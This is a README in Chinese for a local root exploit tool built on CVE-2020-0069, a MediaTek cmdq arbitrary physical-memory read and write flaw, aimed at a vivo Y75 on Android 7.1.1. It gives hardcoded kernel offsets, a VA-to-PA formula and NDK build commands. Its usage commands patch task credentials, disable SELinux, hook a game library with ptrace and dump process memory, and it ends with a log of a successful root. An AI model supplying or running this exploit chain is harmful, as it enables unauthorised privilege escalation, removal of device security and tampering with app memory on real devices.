# 安卓设备提权工具（CVE-2020-0069）

针对 **vivo Y75 (PD1718) / MT6763 / Android 7.1.1 / kernel 4.4.22+** 的临时 root 工具。
所有内核偏移都是这台机器的硬编码值，换机型可能内核 panic。

## 原理

MTK cmdq 驱动的 `cmdq_ioctl(CMDQ_EXEC_COMMAND)` 没有校验用户传入的物理地址，
可以任意物理地址读写。配合 VA→PA 转换即可读写内核内存。

```c
// 内核虚拟地址 -> 物理地址
if (va >= 0xffffffc000000000)
    phys = va - 0xffffffc000000000 + 0x40000000;   // 线性映射区
else
    phys = va - 0xffffff8008080000 + 0x40080000;   // 内核镜像区
```

## 硬限制（重要）

**每次冷启动（断电再上电）只有头一次 cmdq 事务能成功。**
之后固定返回：

```
EXEC_COMMAND ioctl ret=-1 errno=14 (Bad address)
```

暖重启（`adb reboot`）有时候能恢复，但不可靠。所以：

- 提权工具必须开机后**第一个**跑
- 失败就重启，不要在同一 boot 里反复试

## 内核关键地址

```
init_task            0xffffff800936ed30
comm 偏移            0x620
tasks 链表偏移       0x368
selinux_enforcing    0xffffff800967867c   (1 字节，写 0 关闭)
```

## 目录

```
include/     头文件
src/         源码
  mtk_su.cpp         cmdq 物理读写封装（read_phys_public / write_phys_public）
  ptraceh.cpp        提权 + ptrace 断点 + 内存字符串扫描（多功能工具）
  strdump.cpp        独立的内存字符串导出工具
  root_cmd.cpp       提权后执行命令
  memsniff.cpp       内存扫描（找 needle）
  kallsyms.cpp       解析内核符号表
  selinux.cpp        关 SELinux
  probe_root.cpp     提权自检
  test_read.cpp      cmdq 可用性测试（tr）
scripts/
  root.bat          一键流程（Windows）
```

## 编译

需要 Android NDK（r27 测试通过）：

```bash
NDK=/path/to/android-ndk-r27d/toolchains/llvm/prebuilt/windows-x86_64/bin
CXX=$NDK/aarch64-linux-android24-clang++.cmd

# 提权工具（动态链接，需要把 libc++_shared.so 一起推到设备）
$CXX --target=aarch64-linux-android24 -O2 -fPIE -pie \
     -I../include -Wl,-rpath,/data/local/tmp \
     -o ptraceh ptraceh.cpp mtk_su.cpp selinux.cpp kallsyms.cpp \
        disasm.cpp logstub.cpp utils.cpp -llog

# 字符串导出（独立，不依赖 cmdq）
$CXX --target=aarch64-linux-android24 -O2 -fPIE -pie -o strdump strdump.cpp
```

**不要用 `-static-libstdc++`**：静态链接的 TLS 对齐不足，ARM64 Bionic 会拒绝加载
（报 `needs to be at least 64 for ARM64 Bionic`）。必须动态链接 + `-Wl,-rpath,/data/local/tmp`，
并把 `libc++_shared.so` 推到 `/data/local/tmp/`。

## ptraceh 用法

```bash
# 提权 + 在 libSrc.so+0x2352c2c 下断点，dump 函数参数
./ptraceh --uid 10131 --off 0x2352c2c --secs 900 --max 4000

# 提权 + 等游戏登录 + 导出内存里所有可打印字符串
./ptraceh --uid 10131 --strdump /data/local/tmp/strs.txt --strmin 10 --delay 130

# 只导出某个 .so 的可读段
./ptraceh --uid 10131 --strdump /data/local/tmp/libstr.txt --strmin 12 --map libSrc.so
```

参数：

| 参数 | 说明 |
|---|---|
| `--uid` | patch 成的目标 uid（**不要用 0**，见下方坑） |
| `--off` | 断点偏移（相对 libSrc.so 基址） |
| `--secs` | 运行时长 |
| `--max` | 最大命中次数 |
| `--strdump` | 字符串导出模式，值为输出路径 |
| `--strmin` | 最短字符串长度（默认 10） |
| `--delay` | 导出前等待秒数（等游戏登录） |
| `--map` | 只扫 maps 里路径含此子串的段 |
| `--proc` | 目标进程 cmdline 关键字（默认 `com.popcap.pvz2cthdbk`） |

## 踩过的坑

### 1. 不能直接 patch 到 uid=0

patch 成 `uid=0` 后，进程在第一次 `open()` 时会被内核杀掉（没有 oops，也没有 avc denied 日志）。
正确做法是 patch 成普通 app uid（如 `10131`）并给全 caps：

```
CapEff: ffffffffffffffff
```

### 2. root 下 fork 会静默失败

`fork()` 返回 0 但子进程不执行。所以工具都写成**单进程内联**完成全部动作，
不能靠 `system()` 或 `popen()`。

### 3. SELinux 必须读回校验

写完 `selinux_enforcing=0` 要立刻读回确认是 `00`，否则 `/proc/<pid>/mem` 依然 EACCES。
`kallsyms` 在本机对 selinux 符号返回 0，所以有硬编码地址作为 fallback。

### 4. `/proc/<pid>/task` 而不是猜 tid

一开始假设 `threads=0` 是没线程，实际是 `/proc/<pid>/task` 目录项名就是 tid，
用 `readdir` 遍历即可。

### 5. cmdq DMA 缓冲区位置每次不同

有些分配位置读会一直 EFAULT。解决：初始化后先探一次读，
失败就 `cleanup()` 重来，最多 8 次换分配机会。

### 6. 高负载下 cmdq 更容易失败

系统 load average > 20 时成功率明显下降。冷启动后等 20-30 秒再跑最稳。

## 已验证成功记录

```
=== ptraceh start ===
cmdq ready
self pid=12879 uid=2000 comm=proot target=10131
comm_off=620
matched task=0xffffffc016776000
patched cred 0xffffffc018ac2100
selinux write=1
getuid=0 geteuid=0
```

## 免责声明

仅用于自有设备的逆向研究。请勿用于非授权设备。
